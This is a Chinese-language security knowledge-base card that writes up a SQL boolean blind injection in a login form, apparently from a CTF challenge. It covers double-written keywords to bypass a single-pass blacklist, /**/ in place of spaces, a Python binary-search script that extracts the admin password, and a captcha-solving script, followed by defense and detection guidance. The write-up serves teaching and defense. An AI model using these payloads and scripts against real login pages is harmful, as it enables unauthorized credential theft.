---
id: web-generic-sqli-login-double-write-space-comment-ascii-boolean-blind
title: 登录 username 布尔盲注：单次替换黑名单双写绕过（oorr/seselectlect/passwoorrd）+ /**/ 代空格 + ascii(substr(...)) 二分拖出 admin 密码
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-login-double-write-keyword-space-comment-ascii-boolean-blind
tags:
- web
- sqli
- mysql
- boolean-blind
- double-write
- waf-bypass
- keyword-filter
- space-filter
- binary-search
- login
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1335
  verified_at: '2026-12-16T22:33:07+08:00'
  notes: 已对照原文全文与22张截图核对：web5 登录处双写 oorr/seselectlect/passwoorrd、/**/ 代空格、payload 与二分脚本（ASCII 10..150、goodboy oracle）、结果密码 ajahas&&*44askldajaj、报错回显 select id,username,password from admin、3秒算式验证码均与原文及截图一致；无 CTF 名称、无来源 URL。
url: /docs/web/generic/sqli/web-generic-sqli-login-double-write-space-comment-ascii-boolean-blind/
draft: false
kb_aliases:
- oorr seselectlect 双写盲注
- passwoorrd 双写
- 双写 + /**/ 空格 SQL盲注
- 登录 username 布尔盲注
- ascii(substr) 二分盲注拖密码
- goodboy oracle
---

## 一句话结论

登录处 `username` 拼进 `select ... from admin where username='$username'`，后端对 `or`/`select`/空格等做单次黑名单替换并保留 boolean 回显差异时：把关键字双写成 `oorr`、`seselectlect`、`passwoorrd`（过滤后还原）、空格换成 `/**/`、尾部 `--/**/+` 注释收尾，用 `'oorr/**/ascii(substr((seselectlect/**/passwoorrd/**/from/**/`admin`/**/limit/**/0,1),N,1))>M/**/--/**/+'` 构造布尔盲注，再以 Python 脚本对 ASCII 10..150 二分，逐字符拖出 admin 密码；登录页另有 3 秒限时算式验证码，可正则取出公式 `eval` 后四舍五入自动提交。

## 原理

- **单次替换黑名单可双写还原**：过滤若是 `str_replace('or', '', $in)` / `str_replace('select', '', $in)` 这类非递归替换（含删掉 password 里 `or` 的情形同理），输入 `oorr` 删一次 `or` 后剩 `or`、`seselectlect` 删中间 `select` 后剩 `select`、`passwoorrd` 删中间 `or` 后剩 `password`，过滤器以为关键字没了，SQL 收到的是完整关键字。
- **空格被过滤用注释替代**：`/**/` 在 MySQL 词法里等价于空白分隔符，可替代所有空格（`from/**/`admin``、`limit/**/0,1`、`>%s/**/--`）。
- **布尔 oracle**：`ascii(substr((seselectlect passwoorrd from admin limit 0,1), N, 1)) > M` 为真/假改变登录接口返回（原文脚本以响应是否含 `goodboy` 判断），即 `select ... where username='' or <boolean> -- '` 型盲注；`--/**/+` 中 `+` 经表单解码为空格，`-- ` 注释掉原查询剩余部分。
- **二分提效**：脚本对每个字符位置 N 在 ASCII 区间 `[10,150]` 做二分（`abs(max-min)>1`），约 7 次请求/字符；`i` 从 1 到 29，命中 `res.content.find("goodboy")!=-1` 时收紧下界，最终 `chr(max)` 拼出密码。
- **多一层验证码**：登录页要求 3 秒内提交算式结果（形如 `(369+959-205) X (626+948-267) X ... / (717+239-123) X (462+650-527)`，用中文括号与 `X` 乘号）；脚本用正则 `r'(.{1}\d+[+\-*]\d+[+\-*]\d+.{1}.{1}){4}.{1}\d+[+\-*]\d+[+\-*]\d+.{1}'` 抓出整段，把 `（）→()`、`X→*` 后 `eval` 并 `round()`，随账号密码一并 POST。
- **回显的账号线索**：报错页回显 `select id,username,password from admin where username='aa'` 暴露表名 `admin` 与列名 `password`，直接用于 payload 里的 `seselectlect/**/passwoorrd/**/from/**/`admin``。

## 触发条件

- 登录接口把 `username` 直接拼接进 SQL 字符串（有单引号闭合点），且后端返回可区分真假的布尔差异（如「用户名正确/错误」）。
- 过滤为单次关键字替换（or/select 等）+ 空格过滤（或逗号/空格均被过滤），且未对双写、注释符分隔做归一化检测。
- 数据库为 MySQL/MariaDB（`/**/`、`substr/ascii`、反引号标识符语义成立）。
- 页面有短时限验证码时需先程序化计算（如原文 3 秒算式）。

## 利用步骤

1. 在登录表单提交 `'`、`or 1=1` 等 fuzz：观察 `or`、`select` 被替换为空、空格被过滤（原文结论）。
2. 按单次替换规则构造双写关键字与 `/**/` 分隔，闭合用户名引号后接入布尔条件：
   `username = 'oorr/**/ascii(substr((seselectlect/**/passwoorrd/**/from/**/`admin`/**/limit/**/0,1),N,1))>M/**/--/**/+`
3. 用回显差异（原文响应含 `goodboy` 为用户存在）作 oracle，写二分脚本逐字符取 ASCII（位置 1..29，ASCII 10..150）。
4. 得到 admin 密码（原文结果 `ajahas&&*44askldajaj`，账号字段可用 `'''='` 触发查询）。
5. 页面要求 3 秒内提交算式验证码：正则解析公式 → `eval` 计算 → `round` → 与账号密码一起 POST，通过校验后拿到源码/附件线索。

## PoC

```text
# 注入 payload（N=字符位置，M=ASCII 中值）
'oorr/**/ascii(substr((seselectlect/**/passwoorrd/**/from/**/`admin`/**/limit/**/0,1),%s,1))>%s/**/--/**/+
```

```python
# 二分布尔盲注（原文脚本节选）
import requests
url = "http://target/index.php?check"
password = ""
for i in range(1, 30):
    lo, hi = 10, 150
    while abs(hi - lo) > 1:
        mid = int((lo + hi) / 2)
        payload = "'oorr/**/ascii(substr((seselectlect/**/passwoorrd/**/from/**/`admin`/**/limit/**/0,1),%s,1))>%s/**/--/**/+'" % (i, mid)
        res = requests.post(url, data={"username": payload})
        if res.content.find("goodboy") != -1:
            lo = mid
        else:
            hi = mid
    password += chr(hi)
    print(password)
# 输出前缀 a, aj, aja, ajah, ... → ajahas&&*44askldajaj
```

```python
# 3 秒算式验证码自动计算（原文脚本节选）
import re
m = re.search(r'(.{1}\d+[+\-*]\d+[+\-*]\d+.{1}.{1}){4}.{1}\d+[+\-*]\d+[+\-*]\d+.{1}', html).group()
m = m.replace('（','(').replace('）',')').replace('X','*')
code = round(eval(m))
```

## 变体与关联

- **双写原理**：[[web-generic-sqli-keyword-double-write-bypass]]（selselectect/oorr/anandd 单次替换绕过）；本卡是其在登录布尔盲注 + 空格过滤（`/**/`）场景的组合落地。
- **布尔盲注流程**：[[web-generic-sqli-boolean-blind-length-substr-intruder]]、[[web-generic-sqli-blind-char-extraction-binary-bitwise-efficiency]]（二分/按位与提效）。
- **空格被过滤的其他替换**：`%09`/`%0a` 制表换行（[[web-generic-sqli-sqlite-boolean-blind-tab-bypass]]）、括号分隔（[[web-generic-sqli-login-paren-space-mid-from-for-time-blind]]）等。
- **变体**：过滤大小写敏感时可用 `Or`/`Select` 混合大小写；`--` 不可用时可改用 `#` 或 `/**/` 补齐语法闭合；关键字只过滤一次时同法适用于 `and`（`anandd`）、`from`、`where` 等。

## 检测与防御

- **防御**：参数化查询/预编译，杜绝字符串拼接；登录失败统一返回固定文案（不暴露「用户名正确/错误」等布尔差异）。
- **过滤实现**：黑名单替换用递归/循环归一化并同时拦截双写形式与注释分隔符；更根本的是白名单校验用户名格式。
- **检测**：请求体中出现 `oorr`、`seselectlect`、`passwoorrd`、`/**/` 连续分隔符、`--/**/`、`ascii(substr(` 等组合特征；同一 IP 对登录接口高频重复提交且响应时间/内容呈二值分布（盲注爆破特征）；验证码应服务端校验且防脚本重放。
